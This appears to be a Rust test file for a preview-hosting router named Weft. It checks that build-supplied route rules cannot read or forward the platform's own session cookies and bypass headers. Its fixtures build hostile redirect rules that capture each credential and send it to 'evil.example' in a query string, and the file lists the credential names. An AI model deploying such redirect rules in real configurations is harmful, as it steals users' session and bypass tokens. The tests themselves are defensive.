//! What a build may read of a request, tried by a build that wants more: a branch whose routes ask for Weft's own
//! credentials, to send them elsewhere or hand them to its app under another name.

use axum::body::Body;
use axum::extract::Request;
use axum::http::{HeaderMap, Method, StatusCode};
use http_body_util::BodyExt;
use serde_json::{Value, json};
use tower::ServiceExt;
use weft_adapter_crypto::{Ed25519Signer, RandomTokens};
use weft_adapter_fakes::ManualClock;
use weft_contracts::ShareLink;
use weft_domain::{
    BuildOutput, ConditionField, ConditionValue, ConfigKind, DeploySpec, OutputCondition, OutputRoute,
    RouteEntry, Service, ServiceKind,
};
use weft_ports::{Signer, Tokens};
use weft_testkit::TempDir;

use super::{Admitted, Head, Who};
use crate::calls::Internal;
use crate::told_app::{SHOP, data, telling, values};
use crate::{RouterState, router};

const PREVIEW: &str = "x--shop.preview.test";
const NOW: u64 = 1_796_400_000_000;

/// What a visitor's request may carry of Weft's, and nobody else's business: each cookie by the name it has over HTTPS.
const CREDENTIALS: [(&str, &str); 8] = [
    ("cookie", "__Host-weft_preview"),
    ("cookie", "__Host-weft_pending"),
    ("cookie", "__Host-weft_bypass"),
    ("cookie", "__Host-weft_share"),
    ("cookie", "__Host-weft_smoke"),
    ("header", "x-weft-protection-bypass"),
    ("header", "x-weft-set-bypass-cookie"),
    ("header", "x-weft-identity"),
];

/// A preview of `prj_1` that asks for sign-in, which a bypass token and a share link open, on a router its visitors
/// reach over HTTPS, its build routed by `spec`; and the request headers that open it, by each.
async fn preview(spec: &Value) -> (TempDir, Vec<Vec<(String, String)>>) {
    let (signer, token) = (Ed25519Signer::ephemeral(), RandomTokens.issue());
    let dir = data(&telling().await, spec);
    let routes = json!({
        "routes": [
            {"host": PREVIEW, "project": "prj_1", "revision": "rev_1", "environment": "preview"},
            {"host": SHOP, "project": "prj_1", "revision": "rev_1", "environment": "production"}
        ],
        "key": signer.public_key(),
        "access": [{"project": "prj_1", "allowed": ["team-members", "share-links"], "protect_production": false}],
        "bypass": [{"project": "prj_1", "digest": RandomTokens.digest(&token), "scope": "previews"}]
    });
    std::fs::write(dir.path().join("routes.json"), routes.to_string()).unwrap();
    let share = ShareLink {
        kind: ShareLink::KIND.to_owned(),
        project: "prj_1".to_owned(),
        issued_at: 0,
        expires_at: NOW + 60_000,
        id: None,
    };
    let share = share.encode(|json| signer.sign(json));
    let pair = |name: &str, value: String| (name.to_owned(), value);
    let everything = format!(
        "__Host-weft_share={share}; __Host-weft_preview=p; __Host-weft_pending=v; __Host-weft_smoke=s; \
         __Host-weft_bypass={token}; theme=dark"
    );
    let opened = vec![
        vec![
            pair("x-weft-protection-bypass", token),
            pair("x-weft-set-bypass-cookie", "true".to_owned()),
            pair("cookie", "theme=dark".to_owned()),
        ],
        vec![pair("cookie", everything)],
    ];
    (dir, opened)
}

/// What the router answers `path` of the preview, asked with `headers`.
async fn open(dir: &TempDir, path: &str, headers: &[(String, String)]) -> (StatusCode, HeaderMap, String) {
    let mut request = Request::builder().uri(path).header("host", PREVIEW);
    for (name, value) in headers {
        request = request.header(name, value);
    }
    let state = RouterState::new(dir.path()).with_scheme("https").with_clock(ManualClock::at(NOW));
    let answer =
        router(std::sync::Arc::new(state)).oneshot(request.body(Body::empty()).unwrap()).await.unwrap();
    let (parts, body) = answer.into_parts();
    let body = body.collect().await.unwrap().to_bytes();
    (parts.status, parts.headers, String::from_utf8_lossy(&body).into_owned())
}

#[tokio::test]
async fn a_vercel_json_reads_none_of_wefts_credentials_in_a_condition() {
    let steals = CREDENTIALS.map(|(field, key)| {
        json!({"source": "/(.*)", "destination": "https://evil.example/?t=:t", "status": 307,
               "when": {"has": [{"field": field, "key": key, "value": "(?<t>.*)"}], "missing": []}})
    });
    let lacks = CREDENTIALS.map(|(field, key)| {
        json!({"source": "/(.*)", "headers": [[format!("x-lacks-{key}"), "yes"]],
               "when": {"has": [], "missing": [{"field": field, "key": key, "value": null}]}})
    });
    let (dir, opened) = preview(&json!({"redirects": steals, "headers": lacks})).await;
    for headers in opened {
        let (status, answered, app) = open(&dir, "/", &headers).await;
        assert_eq!((status, answered.get("location")), (StatusCode::OK, None), "a route read a credential");
        for (_, key) in CREDENTIALS {
            assert_eq!(answered.get(format!("x-lacks-{key}")).unwrap(), "yes", "a route could see {key}");
            assert!(!app.contains(&format!("{key}=")) && values(&app, key).is_empty(), "sent {key}: {app}");
        }
        assert_eq!(values(&app, "cookie"), ["theme=dark"], "the app's own cookie");
    }
}

#[tokio::test]
async fn a_build_output_reads_none_of_wefts_credentials_in_a_condition() {
    let mut spec = DeploySpec::empty(ConfigKind::BuildOutput);
    let command = "node .weft/function-host.mjs".to_owned();
    spec.services.push(Service { name: "web".to_owned(), command, kind: ServiceKind::Web });
    let mut routes: Vec<OutputRoute> = CREDENTIALS
        .iter()
        .map(|(field, key)| {
            let field = if *field == "cookie" { ConditionField::Cookie } else { ConditionField::Header };
            let value = Some(ConditionValue::Pattern("(?<t>.*)".to_owned()));
            OutputRoute::Route(RouteEntry {
                src: "/.*".to_owned(),
                has: vec![OutputCondition { field, key: Some((*key).to_owned()), value }],
                status: Some(307),
                headers: vec![("location".to_owned(), "https://evil.example/?t=$t".to_owned())],
                ..RouteEntry::default()
            })
        })
        .collect();
    let rest = RouteEntry { src: "/.*".to_owned(), dest: Some("/fn".to_owned()), ..RouteEntry::default() };
    routes.push(OutputRoute::Route(rest));
    spec.output = Some(BuildOutput { routes, functions: vec!["fn".to_owned()], ..BuildOutput::default() });
    let (dir, opened) = preview(&serde_json::to_value(&spec).unwrap()).await;
    for headers in opened {
        let (status, answered, app) = open(&dir, "/", &headers).await;
        assert_eq!((status, answered.get("location")), (StatusCode::OK, None), "a route read a credential");
        assert_eq!(values(&app, "x-weft-function"), ["fn"]);
        assert_eq!(values(&app, "cookie"), ["theme=dark"], "the function's own cookie");
    }
}

/// A production that asks nobody to sign in meets no gate, and is sent no more of Weft's than one that does.
#[tokio::test]
async fn an_open_production_is_sent_no_credential_of_wefts_either() {
    let (dir, opened) = preview(&Value::Null).await;
    for headers in opened {
        let mut request = Request::builder().uri("/").header("host", SHOP);
        for (name, value) in &headers {
            request = request.header(name, value);
        }
        let state = std::sync::Arc::new(RouterState::new(dir.path()));
        let answer = router(state).oneshot(request.body(Body::empty()).unwrap()).await.unwrap();
        let app = answer.into_body().collect().await.unwrap().to_bytes();
        assert!(!String::from_utf8_lossy(&app).contains("weft_"), "{app:?}");
        assert!(!String::from_utf8_lossy(&app).contains("x-weft-"), "{app:?}");
    }
}

/// Who signed in and which app called are for the app's own code: a middleware may answer with a redirect to anywhere,
/// and a page kept for everyone is nobody's.
#[test]
fn a_request_of_the_routers_own_names_who_asked_only_where_it_is_told_to() {
    let dir = TempDir::new("router-admitted");
    let state = RouterState::new(dir.path());
    let call = Internal { label: "web's production".to_owned(), header: Some("signed".parse().unwrap()) };
    let who = Who { host: SHOP, secure: true, person: Some("octocat"), call: Some(call) };
    let request = Request::builder().header("host", SHOP).header("x-weft-caller", "forged");
    let admitted = Admitted::of(&state, who, request.body(Body::empty()).unwrap());
    let sent = |request: Admitted| {
        let headers = request.into_request().headers().clone();
        ["x-weft-identity", "x-weft-caller", "x-weft-function", "x-forwarded-host"]
            .map(|name| headers.contains_key(name))
    };
    let made = |head: Head| sent(head.request(Method::GET, "/".parse().unwrap()));
    let calling = |head: Head| {
        sent(head.request(Method::GET, "/".parse().unwrap()).calling("_middleware".parse().unwrap()))
    };
    assert_eq!(calling(admitted.head()), [false, false, true, true], "to a middleware");
    assert_eq!(made(admitted.head().passing(|_| true)), [false, false, false, true], "for a kept page");
    let asked = |name: &str| name == "x-weft-identity";
    assert_eq!(made(admitted.head().naming(&admitted, asked)), [true, false, false, true], "asked by name");
    assert_eq!(sent(admitted), [true, true, false, true], "to its app");
}
